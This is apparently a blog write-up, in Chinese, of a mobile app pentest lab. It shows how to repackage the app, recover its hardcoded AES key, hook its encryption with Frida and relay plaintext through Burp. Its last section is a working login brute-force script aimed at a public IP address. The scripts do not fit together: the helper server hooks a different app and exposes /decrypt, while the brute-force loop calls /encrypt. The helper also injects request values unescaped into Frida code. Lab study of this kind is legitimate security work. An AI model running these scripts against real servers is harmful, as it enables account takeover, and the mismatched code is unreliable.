---
title: "zangcc"
date: 2026-01-29 19:40:00
tags:
  - Android
  - 靶场
  - Frida
  - 抓包
categories:
  - 移动APP渗透
  - [移动APP渗透, 靶场练习]
---
# zangcc

## 前期准备

https://github.com/zangcc/Encrypted_demo_App

原程序无法直接使用，需要还原源码后，在MainActivity.smali中修改如下。

![image](/img/mobile-app/image-20260129194050-u8ozlme.png)

同时需要修改res/xml/network_security_config.xml文件为如下内容，否则app会抓不到包，原因是禁止明文通信

![image](/img/mobile-app/image-20260129194227-o8nofdd.png)

```bash
<?xml version="1.0" encoding="utf-8"?>
<network-security-config>
    <base-config cleartextTrafficPermitted="true">
        <trust-anchors>
            <certificates src="system"/>
        </trust-anchors>
    </base-config>
</network-security-config>
```

调整完后再次打包签名即可

![image](/img/mobile-app/image-20260129194258-5kqymox.png)

## 渗透测试

### 抓包

通过vpn的形式可直接抓取数据包，程序并未检测代理。数据包中密码字段被进行加密。

![image](/img/mobile-app/image-20260129194703-ggudveq.png)

## 反编译

程序并未加壳，用jadx可直接反编译获取到源码

![image](/img/mobile-app/image-20260129194441-1kesclu.png)

## 加密算法分析

### 全局搜索

通过全局搜索encrypt找到类似加解密函数
![image](/img/mobile-app/image-20260129200659-pkqqeyx.png)

再根据调用实例一步一步跟到加密处

![image](/img/mobile-app/image-20260129200713-3680l9d.png)

![image](/img/mobile-app/image-20260129200803-len849e.png)

可以看到程序主要将password字段用硬编码key“`1234567890123456`”进行了aes加密。

### Frida hook

在调用加密过程中，不可避免的会涉及到一些`String类的getBytes方法`，`base64编码或者Hex编码`。这时侯可以hook这些函数的调用，分析调用栈来找到加密点

![image](/img/mobile-app/image-20260130000334-tauahaf.png)

![image](/img/mobile-app/image-20260130000347-dp9halb.png)

## 明文测试

编写frida脚本，hook加密前的data给到python服务器中转至burp

该脚本主要修改

1. 调用类的方法

```bash
Java.perform(function () {
    let AESCipher = Java.use("com.example.myapplication.AESCipher"); #改类名

    AESCipher["encrypt"].implementation = function (data, key) {
        console.log(`[JS] 原始数据: ${data}`);

        let modifiedData = data;

        // 1. 将数据发送给 Python
        send({
            type: "REQ",
            data: {
                plain: data
            }
        });

        // 2. 阻塞并等待 Python 的回传信号
        // recv 的第一个参数是匹配的类型，第二个是回调函数
        recv("NEW_REQ", function (message) {
            modifiedData = message.payload.plain;
            console.log(`[JS] 收到 Burp 修改后的数据: ${modifiedData}`);
        }).wait(); // .wait() 是同步拦截的关键

        // 3. 使用修改后的数据调用原始函数
        let result = this["encrypt"](modifiedData, key);
        console.log(`[JS] 加密结果: ${result}`);
        return result;
    };
});
```

python脚本

```bash
import argparse
from threading import Thread
from http.server import HTTPServer, BaseHTTPRequestHandler
import sys
import requests
import frida

# 定义端口号
ECHO_PORT = 28080
BURP_PORT = 8080

# 创建一个请求处理器类，继承自 BaseHTTPRequestHandler
class RequestHandler(BaseHTTPRequestHandler):
    # 定义处理请求的方法
    def do_REQUEST(self):
        content_length = int(self.headers.get('content-length', 0))
        self.send_response(200)
        self.end_headers()
        self.wfile.write(self.rfile.read(content_length))

    # 处理响应的方法与处理请求的方法相同
    do_RESPONSE = do_REQUEST

def echo_server_thread():
    print('start echo server at port {}'.format(ECHO_PORT))
    server = HTTPServer(('', ECHO_PORT), RequestHandler)
    server.serve_forever()

t = Thread(target=echo_server_thread)
t.daemon = True
t.start()

# 添加命令行参数解析
parser = argparse.ArgumentParser(description="Frida Python script with command line arguments.")
parser.add_argument("process_name", help="The process name you want to attach to.")  # 包名
parser.add_argument("js_file", help="The path to the Frida JS script.")  # 脚本路径
args = parser.parse_args()

# 通过 USB 设备附加到指定进程
session = frida.get_usb_device().attach(args.process_name)

# 加载 Frida JS 脚本
with open(args.js_file, "r", encoding='utf-8') as f:
    js_code = f.read()
script = session.create_script(js_code)

# 定义处理来自 Frida 脚本的消息的函数
def on_message(message, data):
    if message['type'] == 'send':
        payload = message['payload']
        _type = payload.get('type')
        inner_data = payload.get('data') # 这是一个字典 {'plain': 'admin'}

        if _type == 'REQ':
            # 1. 必须提取出真正的字符串 'admin'，而不是 str(inner_data)
            plain_text = inner_data.get('plain')

            try:
                r = requests.request(
                    'REQUEST',
                    'http://127.0.0.1:{}/'.format(ECHO_PORT),
                    proxies={'http': 'http://127.0.0.1:{}'.format(BURP_PORT)},
                    data=plain_text.encode('utf-8'),
                    timeout=60
                )
                modified_text = r.text.strip()
            except:
                modified_text = plain_text

            # 2. 回传时，必须保持 JS 能够识别的层级结构
            # 必须包含 payload: { plain: ... }
            script.post({
                'type': 'NEW_REQ',
                'payload': {
                    'plain': modified_text
                }
            })

# 为 Frida 脚本设置消息处理函数
script.on('message', on_message)
script.load()

# 使主线程保持运行，等待用户输入
sys.stdin.read()

```

运行python脚本后就可以愉快的渗透了

![image](/img/mobile-app/image-20260130000637-onohvgj.png)

![image](/img/mobile-app/image-20260130000643-u8d1lhu.png)

## 登录爆破

开启一个web服务，同时调用frida的加密方法，将传入的参数进行加密，将加密后的结果返回

```bash
import frida
import sys
from flask import Flask, request, jsonify

app = Flask(__name__)

device = frida.get_usb_device()
session = device.attach("org.tdyoa.mcdfmv")  # 使用你的APP包名替换

@app.route('/decrypt', methods=['POST'])
def decrypt():
    encrypted_data = request.json['encrypted_data']
    decrypt_key = request.json['decrypt_key']

    script = session.create_script("""
        Java.perform(function() {
            var EncryptUtil = Java.use('com.qq.lib.EncryptUtil');
            var encrypted_data = '%s';
            var decrypt_key = '%s';

            var decrypted_data = EncryptUtil.decrypt(encrypted_data, decrypt_key);
            send(decrypted_data);
        });
    """ % (encrypted_data, decrypt_key))

    decrypted_data = None

    def on_message(message, data):
        nonlocal decrypted_data
        if message['type'] == 'send':
            decrypted_data = message['payload']

    script.on('message', on_message)
    script.load()
    script.unload()

    return jsonify({'decrypted_data': decrypted_data})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)

```

然后用python发起两次网络请求，第一次是请求加密值第二次是发起爆破请求

```bash
import requests

# 你的密码字典
passwords = ["123456", "password", "admin888", "666888"]
target_url = "http://154.219.107.47:5011/login" # 真实的 App 后端地址

for pwd in passwords:
    # 1. 调自己的 API 让 App 帮忙加密
    res = requests.post("http://localhost:5000/encrypt", json={
        "data": pwd,
        "key": "1234567890123456"
    }).json()

    #拿到加密后的数据
    encrypted_pwd = res.get('encrypted_data')
    print(f"[*] 正在尝试密码: {pwd} -> 密文: {encrypted_pwd}")

    # 2. 拿着密文去撞库
    login_data = {
        "username": "admin",
        "encryptedPassword": encrypted_pwd
    }

    response = requests.post(target_url, json=login_data)

    if response.status_code == 200:
        print(f"[+++] 爆破成功！密码是: {pwd}")
        break
```

结果

![image](/img/mobile-app/image-20260130010158-xq3usw3.png)
